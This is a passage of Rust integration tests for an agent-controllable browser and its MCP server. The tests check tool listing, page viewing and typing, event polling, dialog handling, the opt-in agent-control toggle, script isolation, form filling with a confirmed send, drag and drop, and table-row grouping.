/// IT-204: the MCP server (`pw-mcp`) drives the browser end to end: initialize → tools/list → open_page → view
/// → type with submit → read → click → close_page.
#[test]
#[ignore]
fn it204_mcp_end_to_end() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    let server = std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it204");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut rpc = |method: &str, params: Value| -> Value {
        id += 1;
        writeln!(
            in_tx,
            "{}",
            json!({"jsonrpc": "2.0", "id": id, "method": method, "params": params})
        )
        .unwrap();
        let mut line = String::new();
        out.read_line(&mut line).unwrap();
        let v: Value = serde_json::from_str(&line).unwrap();
        assert_eq!(v["id"], id);
        v["result"].clone()
    };
    let init = rpc(
        "initialize",
        json!({"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "it", "version": "0"}}),
    );
    assert_eq!(init["serverInfo"]["name"], "purowser");
    let tools = rpc("tools/list", json!({}));
    let names: Vec<&str> = tools["tools"]
        .as_array()
        .unwrap()
        .iter()
        .map(|t| t["name"].as_str().unwrap())
        .collect();
    for want in [
        "open_page",
        "view",
        "read",
        "click",
        "type",
        "press",
        "select",
        "check",
        "scroll",
        "close_page",
    ] {
        assert!(names.contains(&want), "{want} missing from {names:?}");
    }
    let tool =
        |rpc: &mut dyn FnMut(&str, Value) -> Value, name: &str, arguments: Value| -> String {
            let r = rpc("tools/call", json!({"name": name, "arguments": arguments}));
            let text = r["content"][0]["text"].as_str().unwrap().to_string();
            assert_eq!(r["isError"], false, "{name}: {text}");
            text
        };
    let opened = tool(&mut rpc, "open_page", json!({"url": fx.url("/keys")}));
    let page = opened.split_whitespace().nth(1).unwrap().to_string();
    let view = tool(&mut rpc, "view", json!({"page": page}));
    let query = view.lines().find(|l| l.contains("\"Query\"")).expect(&view);
    // A text field is editable unless it says otherwise.
    assert!(
        query.contains("textbox") && !query.contains("read-only"),
        "{query}"
    );
    let r = query
        .trim_start_matches('[')
        .split(']')
        .next()
        .unwrap()
        .parse::<u32>()
        .unwrap();
    tool(
        &mut rpc,
        "type",
        json!({"page": page, "ref": r, "text": "dogs", "submit": true}),
    );
    assert!(tool(&mut rpc, "read", json!({"page": page})).contains("submitted dogs"));
    assert!(
        view.contains("\"Under\"")
            && view
                .lines()
                .any(|l| l.contains("\"Under\"") && l.contains("obscured")),
        "{view}"
    );

    // Changes only: just the field typed into since the last view, then nothing.
    let changed = tool(&mut rpc, "view", json!({"page": page, "changes": true}));
    assert!(
        changed.contains("changes since your last view") && changed.contains(r#"value="dogs""#),
        "{changed}"
    );
    assert_eq!(
        changed.lines().filter(|l| l.starts_with('[')).count(),
        1,
        "{changed}"
    );
    let again = tool(&mut rpc, "view", json!({"page": page, "changes": true}));
    assert!(again.contains("no changes since your last view"), "{again}");
    let shot = rpc(
        "tools/call",
        json!({"name": "screenshot", "arguments": {"page": page}}),
    );
    assert_eq!(shot["content"][0]["type"], "image", "{shot}");
    assert_eq!(shot["content"][0]["mimeType"], "image/jpeg");

    // Errors come back as tool errors the model can read, not protocol failures.
    let err = rpc(
        "tools/call",
        json!({"name": "click", "arguments": {"page": page, "ref": 99999}}),
    );
    assert_eq!(err["isError"], true);
    assert!(
        err["content"][0]["text"]
            .as_str()
            .unwrap()
            .starts_with("ref_not_found")
    );

    tool(&mut rpc, "close_page", json!({"page": page}));
    assert_eq!(tool(&mut rpc, "list_pages", json!({})), "no pages");
    assert_eq!(tab_id(&app.active_tab()), tab_id(&app.tabs()[0]));
    drop(in_tx);
    server.join().unwrap();
    app.quit();
}

/// IT-205: agent event stream (`events.poll`: own pages only, long poll) and JS dialogs in agent tabs (reported
/// as an effect and an event, answered with `page.dialog`, never shown to the user).
#[test]
#[ignore]
fn it205_agent_events_and_dialogs() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut agent = Agent::connect(app.profile());
    agent.ok(
        "hello",
        json!({"protocol": pw_protocol::PROTOCOL_VERSION, "token": "it205"}),
    );
    let start = agent.ok("events.poll", json!({}))["next"].as_u64().unwrap();
    let p = agent.ok("page.open", json!({"url": fx.url("/dialogs")}))["page"].clone();

    let got = agent.ok("events.poll", json!({"since": start, "page": p}));
    let kinds: Vec<&str> = got["events"]
        .as_array()
        .unwrap()
        .iter()
        .map(|e| e["kind"].as_str().unwrap())
        .collect();
    assert!(kinds.contains(&"page.load"), "{kinds:?}");
    let mut since = got["next"].as_u64().unwrap();

    // The user's own navigation never shows up in the agent's stream.
    app.call(Command::Navigate {
        text: fx.url("/page?title=Elsewhere"),
    });
    app.wait(None, "finished", 0);
    assert_eq!(
        agent.ok("events.poll", json!({"since": since, "timeout_ms": 300}))["events"],
        json!([])
    );

    let tree = agent.ok("tree.view", json!({"page": p}));
    let confirm = node(&tree, "button", "confirm")["ref"].clone();
    let clicked = agent.ok("act.click", json!({"page": p, "target": {"ref": confirm}}));
    assert_eq!(
        clicked["effects"]["dialogs"],
        json!(["confirm: sure?"]),
        "{clicked}"
    );
    let ev = agent.ok("events.poll", json!({"since": since, "timeout_ms": 2000}));
    let dialog = ev["events"]
        .as_array()
        .unwrap()
        .iter()
        .find(|e| e["kind"] == "dialog.open")
        .expect("dialog event");
    assert_eq!(
        dialog["data"],
        json!({"type": "confirm", "message": "sure?", "default": ""})
    );
    since = ev["next"].as_u64().unwrap();

    // While it is open, scripts can't run: actions fail fast with reason `dialog`, not after a timeout.
    let t = Instant::now();
    assert_eq!(
        agent.call("tree.read", json!({"page": p})),
        Err("not_actionable".into())
    );
    assert!(t.elapsed() < Duration::from_secs(3));
    // The dialog is not presented in the user's window.
    assert!(app.state()["windows"][0]["sheet"].is_null());

    agent.ok("page.dialog", json!({"page": p, "accept": true}));
    assert_eq!(
        agent.call("page.dialog", json!({"page": p, "accept": true})),
        Err("invalid_request".into())
    );
    let tree = agent.ok("tree.view", json!({"page": p}));
    assert!(agent.ok("tree.read", json!({"page": p})).is_object());
    let prompt = node(&tree, "button", "prompt")["ref"].clone();
    agent.ok("act.click", json!({"page": p, "target": {"ref": prompt}}));
    agent.ok(
        "page.dialog",
        json!({"page": p, "accept": true, "text": "Ada"}),
    );
    // The page resumes after the answer; its title change lands a moment later.
    let deadline = Instant::now() + Duration::from_secs(3);
    let mut title = String::new();
    while title != "prompt:Ada" && Instant::now() < deadline {
        title = agent.ok("page.list", json!({}))["pages"][0]["title"]
            .as_str()
            .unwrap()
            .to_string();
        std::thread::sleep(Duration::from_millis(25));
    }
    assert_eq!(title, "prompt:Ada");

    // Long poll wakes on the next event; closing the page is an event too.
    let since = agent.ok("events.poll", json!({"since": since}))["next"]
        .as_u64()
        .unwrap();
    let waiter = {
        let path = app.profile().to_path_buf();
        let p = p.clone();
        std::thread::spawn(move || {
            let mut other = Agent::connect(&path);
            other.ok(
                "hello",
                json!({"protocol": pw_protocol::PROTOCOL_VERSION, "token": "it205"}),
            );
            other.ok(
                "events.poll",
                json!({"since": since, "page": p, "timeout_ms": 10_000}),
            )
        })
    };
    std::thread::sleep(Duration::from_millis(300));
    agent.ok("page.close", json!({"page": p}));
    let woke = waiter.join().unwrap();
    let kinds: Vec<&str> = woke["events"]
        .as_array()
        .unwrap()
        .iter()
        .map(|e| e["kind"].as_str().unwrap())
        .collect();
    assert_eq!(kinds, ["page.close"]);
    app.quit();
}

/// IT-206: the Python SDK (`sdk/python`) against the real browser (`sdk/python/tests/smoke.py`).
#[test]
#[ignore]
fn it206_python_sdk_smoke() {
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let sdk = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../sdk/python");
    let out = std::process::Command::new("python3")
        .arg("-I")
        .arg(sdk.join("tests/smoke.py"))
        .arg(&sdk)
        .arg(app.profile())
        .arg(fx.url("").trim_end_matches('/'))
        .output()
        .expect("run python3");
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        out.status.success() && text.contains("python smoke ok"),
        "{text}"
    );
    app.quit();
}

/// IT-207: "Allow Agent Control" in the app menu: off by default, turning it on brings the socket up, turning it
/// off drops connected agents (`forbidden`) and removes the socket; the choice survives a restart.
#[test]
#[ignore]
fn it207_agent_control_menu_toggle() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&[&fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let path_file = app.profile().join("control-socket");
    assert!(!path_file.exists(), "agent control must be off by default");

    let toggle = |app: &mut App| {
        app.call(Command::MenuAction {
            selector: "toggleAgentControl:".into(),
        })
    };
    toggle(&mut app);
    let mut agent = Agent::connect(app.profile());
    agent.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    assert_eq!(agent.ok("page.list", json!({}))["pages"], json!([]));

    // A long poll in progress ends when control is turned off, instead of running out its 60 s.
    let waiter = {
        let path = app.profile().to_path_buf();
        std::thread::spawn(move || {
            let mut w = Agent::connect(&path);
            w.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
            let since = w.ok("events.poll", json!({}))["next"].clone();
            let t = Instant::now();
            let r = w.call("events.poll", json!({"since": since, "timeout_ms": 60_000}));
            (r, t.elapsed())
        })
    };
    std::thread::sleep(Duration::from_millis(400));
    toggle(&mut app);
    let (r, waited) = waiter.join().unwrap();
    assert_eq!(r, Err("forbidden".into()));
    assert!(waited < Duration::from_secs(3), "{waited:?}");
    assert!(!path_file.exists());
    assert_eq!(agent.call("page.list", json!({})), Err("forbidden".into()));

    // On again, and remembered across a restart.
    toggle(&mut app);
    assert!(path_file.exists());
    let profile = app.quit_keep_profile();
    let mut app = App::launch_in(profile, &[&fx.url("/page?title=Again")]);
    app.wait(None, "finished", 0);
    let mut agent = Agent::connect(app.profile());
    agent.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    toggle(&mut app);
    app.quit();
}

/// IT-208: the page world can't see the agent's isolated world (no globals, no message handlers,
/// no DOM marks) after the agent viewed, clicked, typed and read; and the tree walk time on a ~5k-node page.
#[test]
#[ignore]
fn it208_isolation_and_tree_cost() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut agent = Agent::connect(app.profile());
    agent.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let p = agent.ok("page.open", json!({"url": fx.url("/detector")}))["page"].clone();
    let tree = agent.ok("tree.view", json!({"page": p}));
    let q = node(&tree, "textbox", "Q")["ref"].clone();
    agent.ok(
        "act.type",
        json!({"page": p, "target": {"ref": q}, "text": "probe"}),
    );
    agent.ok("act.hover", json!({"page": p, "target": {"ref": q}}));
    agent.ok("tree.read", json!({"page": p}));
    agent.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#b"}}),
    );
    let text = agent.ok("tree.read", json!({"page": p}))["text"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(
        text.contains("clean"),
        "the page detected the agent: {text}"
    );
    agent.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#self"}}),
    );
    let text = agent.ok("tree.read", json!({"page": p}))["text"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(
        text.contains("FOUND global:__probe"),
        "the detector must catch a planted trace: {text}"
    );

    let big = agent.ok("page.open", json!({"url": fx.url("/big")}))["page"].clone();
    let mut times = Vec::new();
    let mut size = 0;
    for _ in 0..20 {
        let t = Instant::now();
        let tree = agent.ok("tree.view", json!({"page": big, "budget_bytes": 0}));
        times.push(t.elapsed());
        size = serde_json::to_string(&tree).unwrap().len();
        assert_eq!(
            tree["nodes"].as_array().unwrap().len(),
            1000,
            "250 × (link, textbox, button, combobox)"
        );
    }
    times.sort();
    let p50 = times[times.len() / 2];
    let p95 = times[times.len() * 95 / 100];
    eprintln!(
        "tree.view on /big (1000 interactive / ~5k nodes): p50 {p50:?} p95 {p95:?}, {size} bytes"
    );
    // Debug build: generous bound here; the T2-TREE threshold is judged on the profiling build.
    assert!(p95 < Duration::from_secs(2), "p95 {p95:?}");
    app.quit();
}

/// IT-209: a page whose subresources never finish loading is handed over once its document is parsed and its
/// stylesheets are in (`loading: true`), soon after, instead of failing the navigation after 30 s.
#[test]
#[ignore]
fn it209_navigation_with_endless_subresources() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut agent = Agent::connect(app.profile());
    agent.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let t = Instant::now();
    let page = agent.ok("page.open", json!({"url": fx.url("/endless")}));
    let took = t.elapsed();
    assert_eq!(page["loading"], true, "{page}");
    assert!(
        took >= Duration::from_secs(1) && took < Duration::from_secs(6),
        "{took:?}"
    );
    let tree = agent.ok("tree.view", json!({"page": page["page"]}));
    node(&tree, "button", "Ready");
    app.quit();
}

/// IT-277: a page busy with its own scripts once parsed (an ad-heavy news site) is handed over. WebKit says when the
/// document is parsed; asking the page waited behind its scripts, and a page busy for longer than the load's
/// timeout failed `page.open` although it was usable. The readiness wait is bounded the same way.
#[test]
#[ignore]
fn it277_busy_page_is_handed_over() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut agent = Agent::connect(app.profile());
    agent.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let t = Instant::now();
    let page = agent.ok(
        "page.open",
        json!({"url": fx.url("/endless?ms=60000&busy=45000")}),
    );
    let took = t.elapsed();
    assert_eq!(page["loading"], true, "{page}");
    assert_eq!(page["readiness"]["ready"], false, "{page}");
    assert_eq!(
        page["readiness"]["waiting_for"], "the page to respond",
        "{page}"
    );
    assert!(
        took >= Duration::from_secs(9) && took < Duration::from_secs(20),
        "{took:?}"
    );
    agent.ok("page.close", json!({"page": page["page"]}));
    app.quit();
}

/// IT-278: `act.fill_form` fills a form as one action: text typed (replacing what a field held), an option picked,
/// a checkbox set, and a field that appears only after an earlier one is filled (the city list after the country)
/// is waited for. It settles once, so it costs less than the same fields one by one. A field that can't be filled
/// says which it was and how many came before it. Through MCP, `fill_form` answers with what the form's send
/// button would send, so the click can be confirmed at once.
#[test]
#[ignore]
fn it278_fill_form() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let p = a.ok("page.open", json!({"url": fx.url("/apply")}))["page"].clone();
    let sel = |css: &str| json!({"selector": css});
    a.ok(
        "act.type",
        json!({"page": p, "target": sel("[name=name]"), "text": "old"}),
    );
    let t = Instant::now();
    let r = a.ok(
        "act.fill_form",
        json!({"page": p, "fields": [
            {"target": sel("[name=name]"), "text": "Alex Doe"},
            {"target": sel("[name=email]"), "text": "alex@example.com"},
            {"target": sel("[name=country]"), "label": "Germany"},
            {"target": sel("[name=city]"), "label": "Berlin"},
            {"target": sel("[name=terms]"), "checked": true},
        ]}),
    );
    let took = t.elapsed();
    assert!(r["settled_ms"].as_u64().is_some(), "{r}");
    // One settle: two typed fields, two picks and a click one by one wait 0.6 + 0.6 + 1.5 + 1.5 + 1.5 s for a
    // reaction at least, on top of the typing (about 3.3 s of keys at the default pace, the same either way); the
    // city's 300 ms wait comes on top here. Filled as one it takes about 5 s on a debug build.
    assert!(took < Duration::from_millis(6000), "{took:?}");
    let tree = a.ok("tree.view", json!({"page": p}));
    assert_eq!(
        node(&tree, "textbox", "Full name")["value"],
        "Alex Doe",
        "{tree}"
    );
    assert_eq!(node(&tree, "textbox", "Email")["value"], "alex@example.com");
    assert_eq!(node(&tree, "combobox", "Country")["value"], "Germany");
    assert_eq!(node(&tree, "combobox", "City")["value"], "Berlin");
    assert_eq!(
        node(&tree, "checkbox", "I agree to the terms")["state"]["checked"],
        true
    );
    // A field that isn't there: which one, and how many were filled.
    let e = a.call(
        "act.fill_form",
        json!({"page": p, "fields": [
            {"target": sel("[name=name]"), "text": "Sam"},
            {"target": sel("[name=nothing]"), "text": "x"},
        ]}),
    );
    assert!(e.is_err());
    assert_eq!(a.last_error["data"]["field"], 1, "{}", a.last_error);
    assert_eq!(a.last_error["data"]["filled"], 1, "{}", a.last_error);
    assert!(
        a.last_error["message"]
            .as_str()
            .unwrap()
            .starts_with("field 1:"),
        "{}",
        a.last_error
    );
    // One of text / label / value / checked per field.
    assert!(
        a.call(
            "act.fill_form",
            json!({"page": p, "fields": [{"target": sel("[name=name]")}]})
        )
        .is_err()
    );

    // MCP: the answer shows what the send button would send; the confirmed click sends it.
    use std::io::{BufRead, BufReader, Write};
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it278");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut tool = |name: &str, arguments: Value| -> String {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": name, "arguments": arguments}});
        writeln!(in_tx, "{msg}").unwrap();
        loop {
            let mut line = String::new();
            out.read_line(&mut line).unwrap();
            let v: Value = serde_json::from_str(&line).unwrap();
            if v["id"] == id {
                assert_eq!(v["result"]["isError"], false, "{name}: {v}");
                return v["result"]["content"][0]["text"]
                    .as_str()
                    .unwrap()
                    .to_string();
            }
        }
    };
    let opened = tool("open_page", json!({"url": fx.url("/apply"), "new": true}));
    let mp = opened.split_whitespace().nth(1).unwrap().to_string();
    let r = |view: &str, name: &str| -> u64 {
        let line = view
            .lines()
            .find(|l| l.contains(&format!("\"{name}\"")))
            .expect(view);
        line.trim_start_matches('[')
            .split(']')
            .next()
            .unwrap()
            .parse()
            .unwrap()
    };
    let (name, country, terms) = (
        r(&opened, "Full name"),
        r(&opened, "Country"),
        r(&opened, "I agree to the terms"),
    );
    let filled = tool(
        "fill_form",
        json!({"page": mp, "fields": [
            {"ref": name, "text": "Alex Doe"},
            {"ref": country, "option": "Portugal"},
            {"ref": terms, "checked": true},
        ]}),
    );
    assert!(filled.starts_with("filled 3 fields"), "{filled}");
    assert!(
        filled.contains("Send application") && filled.contains("confirm: true"),
        "{filled}"
    );
    assert!(
        filled.contains("Alex Doe") && filled.contains("Portugal"),
        "{filled}"
    );
    let send = filled
        .lines()
        .find(|l| l.contains("Send application"))
        .and_then(|l| l.trim_start_matches('[').split(']').next())
        .and_then(|n| n.parse::<u64>().ok())
        .expect(&filled);
    tool("click", json!({"page": mp, "ref": send, "confirm": true}));
    let pages = tool("list_pages", json!({}));
    assert!(
        pages.contains("sent: name=Alex+Doe")
            && pages.contains("country=Portugal")
            && pages.contains("terms=yes"),
        "{pages}"
    );
    app.quit();
}

/// IT-279: a click that loads another page has reacted. The settle used to compare the new document's activity
/// count with the old one's (counts start again in every document), take it for "nothing happened yet" and wait
/// the whole first-reaction grace (1.5 s) on every link and every form that sent. It now settles as a load does:
/// loaded, then quiet. What the agent gets is the new page, ready.
#[test]
#[ignore]
fn it279_navigating_click_settles_with_the_load() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let p = a.ok("page.open", json!({"url": fx.url("/page?title=Start")}))["page"].clone();
    for i in 0..3 {
        let title = if i == 0 {
            "Start".to_string()
        } else {
            format!("Start{}", "-next".repeat(i))
        };
        let tree = a.ok("tree.view", json!({"page": p}));
        let link = node(&tree, "link", "next")["ref"].clone();
        let r = a.ok("act.click", json!({"page": p, "target": {"ref": link}}));
        let next = format!("{title}-next");
        assert!(
            r["effects"]["nav"]
                .as_str()
                .is_some_and(|u| u.contains(&next)),
            "{r}"
        );
        let ms = r["settled_ms"].as_u64().unwrap();
        assert!(
            ms < 1200,
            "a navigating click waited the grace: {ms} ms ({r})"
        );
        // Settled means the new page is there.
        let read = a.ok("tree.read", json!({"page": p, "format": "text"}));
        assert!(read["text"].as_str().unwrap().contains(&next), "{read}");
    }
    // Within a document the grace stands: IT-221's late reaction.
    app.quit();
}

/// IT-280: drag and drop by refs. On a page with draggable elements the view lists them (op `drag`) and the named
/// sections they can go to, an empty one too, each element `within` its section; `act.drag` from a card's ref to a
/// section's ref moves it. A page without draggable elements lists no sections. A selector from another tool's
/// dialect (`text=…`) is refused with what to use instead.
#[test]
#[ignore]
fn it280_drag_by_refs() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let p = a.ok("page.open", json!({"url": fx.url("/board")}))["page"].clone();
    let tree = a.ok("tree.view", json!({"page": p}));
    let applied = node(&tree, "region", "Applied")["ref"].clone();
    let shortlist = node(&tree, "region", "Shortlist")["ref"].clone();
    let ken = node(&tree, "generic", "Ken Ito");
    assert!(
        ken["ops"].as_array().unwrap().iter().any(|o| o == "drag"),
        "{tree}"
    );
    assert_eq!(ken["within"], applied, "{tree}");
    let r = a.ok(
        "act.drag",
        json!({"page": p, "target": {"ref": ken["ref"]}, "to": {"ref": shortlist}}),
    );
    let _ = r;
    let tree = a.ok("tree.view", json!({"page": p}));
    assert_eq!(
        node(&tree, "generic", "Ken Ito")["within"],
        shortlist,
        "{tree}"
    );
    assert_eq!(
        node(&tree, "generic", "Ana Ruiz")["within"],
        applied,
        "{tree}"
    );
    // No draggable elements: no sections listed.
    let q = a.ok("page.open", json!({"url": fx.url("/apply")}))["page"].clone();
    let tree = a.ok("tree.view", json!({"page": q}));
    assert!(
        !tree["nodes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|n| n["role"] == "region"),
        "{tree}"
    );
    // Another tool's selector: refused, saying what to use.
    assert!(
        a.call(
            "act.click",
            json!({"page": p, "target": {"selector": "text=Ken Ito"}})
        )
        .is_err()
    );
    let msg = a.last_error.to_string();
    assert!(msg.contains("use a ref from view"), "{msg}");
    app.quit();
}

/// IT-282: a data table's rows are items. Links of the same name are told apart by their row, named by its cells'
/// own words (`Berlin | Full-time`: not the link's name again), so the agent needs no separate read. A row of links
/// only says nothing more and is no item; nor is a layout table's row.
#[test]
#[ignore]
fn it282_table_rows_are_items() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let p = a.ok("page.open", json!({"url": fx.url("/jobs")}))["page"].clone();
    let tree = a.ok("tree.view", json!({"page": p}));
    let nodes = tree["nodes"].as_array().unwrap();
    let berlin = nodes
        .iter()
        .find(|n| n["url"].as_str().is_some_and(|u| u.contains("Berlin")))
        .unwrap_or_else(|| panic!("{tree}"));
    let row = node(&tree, "row", "Berlin | Full-time");
    assert_eq!(berlin["within"], row["ref"], "{tree}");
    // The row comes before its link, once.
    let at = |r: &Value| nodes.iter().position(|n| n["ref"] == *r).unwrap();
    assert!(at(&row["ref"]) < at(&berlin["ref"]), "{tree}");
    assert_eq!(
        nodes.iter().filter(|n| n["role"] == "row").count(),
        2,
        "{tree}"
    );
    for name in ["Docs", "Code", "Layout link"] {
        assert!(node(&tree, "link", name).get("within").is_none(), "{tree}");
    }
    // A find that hits a few items lists each whole: the city is only in the item's own text, and its buttons come
    // with it (not another item's), so "Save" can be pressed with no second look.
    let p = a.ok("page.open", json!({"url": fx.url("/job-list")}))["page"].clone();
    let found = a.ok("tree.view", json!({"page": p, "find": "Berlin"}));
    let nodes = found["nodes"].as_array().unwrap();
    let item = nodes
        .iter()
        .find(|n| {
            n["name"].as_str().is_some_and(|t| t.contains("Berlin")) && n["role"] == "listitem"
        })
        .unwrap_or_else(|| panic!("{found}"));
    let names = |role: &str| -> Vec<Value> {
        nodes
            .iter()
            .filter(|n| n["role"] == role && n["within"] == item["ref"])
            .map(|n| n["name"].clone())
            .collect()
    };
    assert_eq!(names("button"), [json!("Save"), json!("Hide")], "{found}");
    assert_eq!(names("link"), [json!("Rust Engineer")], "{found}");
    assert_eq!(
        nodes.iter().filter(|n| n["role"] == "button").count(),
        2,
        "{found}"
    );
    let save = nodes
        .iter()
        .find(|n| n["role"] == "button" && n["name"] == "Save")
        .unwrap();
    let hide = nodes
        .iter()
        .find(|n| n["role"] == "button" && n["name"] == "Hide")
        .unwrap()["ref"]
        .clone();
    a.ok(
        "act.click",
        json!({"page": p, "target": {"ref": save["ref"]}}),
    );
    wait_title(&mut a, &p, "saved Berlin");
    // Words in the links of three items (and so in the items' own text too): three items, each whole.
    let found = a.ok("tree.view", json!({"page": p, "find": "Rust Engineer"}));
    let nodes = found["nodes"].as_array().unwrap();
    let count = |role: &str| nodes.iter().filter(|n| n["role"] == role).count();
    assert_eq!((count("link"), count("button")), (3, 6), "{found}");
    // Under a tight budget what has the words is kept before what only came with its item: no item's button while
    // another item's link is cut.
    for budget in (200..=2000).step_by(100) {
        let found = a.ok(
            "tree.view",
            json!({"page": p, "find": "Rust Engineer", "budget_bytes": budget}),
        );
        let nodes = found["nodes"].as_array().unwrap();
        let count = |role: &str| nodes.iter().filter(|n| n["role"] == role).count();
        assert!(
            count("button") == 0 || count("link") == 3,
            "budget {budget}: {found}"
        );
    }
    // Many items hit: a scan of the list, each with what matched only.
    let found = a.ok("tree.view", json!({"page": p, "find": "Engineer"}));
    let nodes = found["nodes"].as_array().unwrap();
    let count = |role: &str| nodes.iter().filter(|n| n["role"] == role).count();
    assert_eq!((count("link"), count("button")), (6, 0), "{found}");
    // An element of this page that went (its item hidden) and was collected takes its entry with it; its ref is
    // then still stale as one of this page's, not said to be from an earlier page.
    let kept = |app: &mut App| -> u64 {
        app.call(Command::EvalIsolated {
            tab: Some(page_tab(&p)),
            js: "return String(globalThis.__pw.refsKept().kept);".into(),
        })
        .as_str()
        .and_then(|n| n.parse().ok())
        .unwrap()
    };
    let before = kept(&mut app);
    a.ok("act.click", json!({"page": p, "target": {"ref": hide}}));
    let deadline = Instant::now() + Duration::from_secs(15);
    loop {
        let has_call = app.call(Command::CollectGarbage {
            tab: Some(page_tab(&p)),
        });
        assert_eq!(has_call, true, "this WebKit can't be asked to collect");
        std::thread::sleep(Duration::from_millis(200));
        let now = kept(&mut app);
        // The item, its link and its two buttons had refs: four entries at least go.
        if now + 4 <= before {
            break;
        }
        assert!(
            Instant::now() < deadline,
            "entries of the removed item stayed: {before} before, {now} now"
        );
    }
    let r = a.call_raw(
        "act.click",
        json!({"page": p, "target": {"ref": save["ref"]}}),
    );
    assert_eq!(r.err().as_deref(), Some("ref_stale"), "{}", a.last_error);
    assert!(
        !a.last_error.to_string().contains("before it changed"),
        "{}",
        a.last_error
    );
    app.quit();
}

/// IT-281: tool groups come on by themselves (MCP). A page whose site has a saved workflow lists it in the answer
/// and turns `workflows` on, and the client is told the list changed. Reading pages turns nothing on: `read_pages`
/// and the background run's tools are listed from the start. A tool that is off still answers when called by name
/// (`save_workflow` here).
#[test]
#[ignore]
fn it281_tool_groups_come_on_by_themselves() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it281");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut changed = 0;
    let mut rpc = |method: &str, params: Value, changed: &mut usize| -> Value {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": method, "params": params});
        writeln!(in_tx, "{msg}").unwrap();
        loop {
            let mut line = String::new();
            out.read_line(&mut line).unwrap();
            let v: Value = serde_json::from_str(&line).unwrap();
            if v["method"] == "notifications/tools/list_changed" {
                *changed += 1;
            } else if v["id"] == id {
                return v["result"].clone();
            }
        }
    };
    let names = |r: &Value| -> Vec<String> {
        r["tools"]
            .as_array()
            .unwrap()
            .iter()
            .map(|t| t["name"].as_str().unwrap().to_string())
            .collect()
    };
    let text = |r: &Value| r["content"][0]["text"].as_str().unwrap().to_string();
    let listed = names(&rpc("tools/list", json!({}), &mut changed));
    assert!(
        !listed.contains(&"run_workflow".to_string()) && !listed.contains(&"extract".to_string()),
        "{listed:?}"
    );
    // Off, but answers by name.
    let prefix = fx.url("/page").trim_start_matches("http://").to_string();
    let saved = rpc(
        "tools/call",
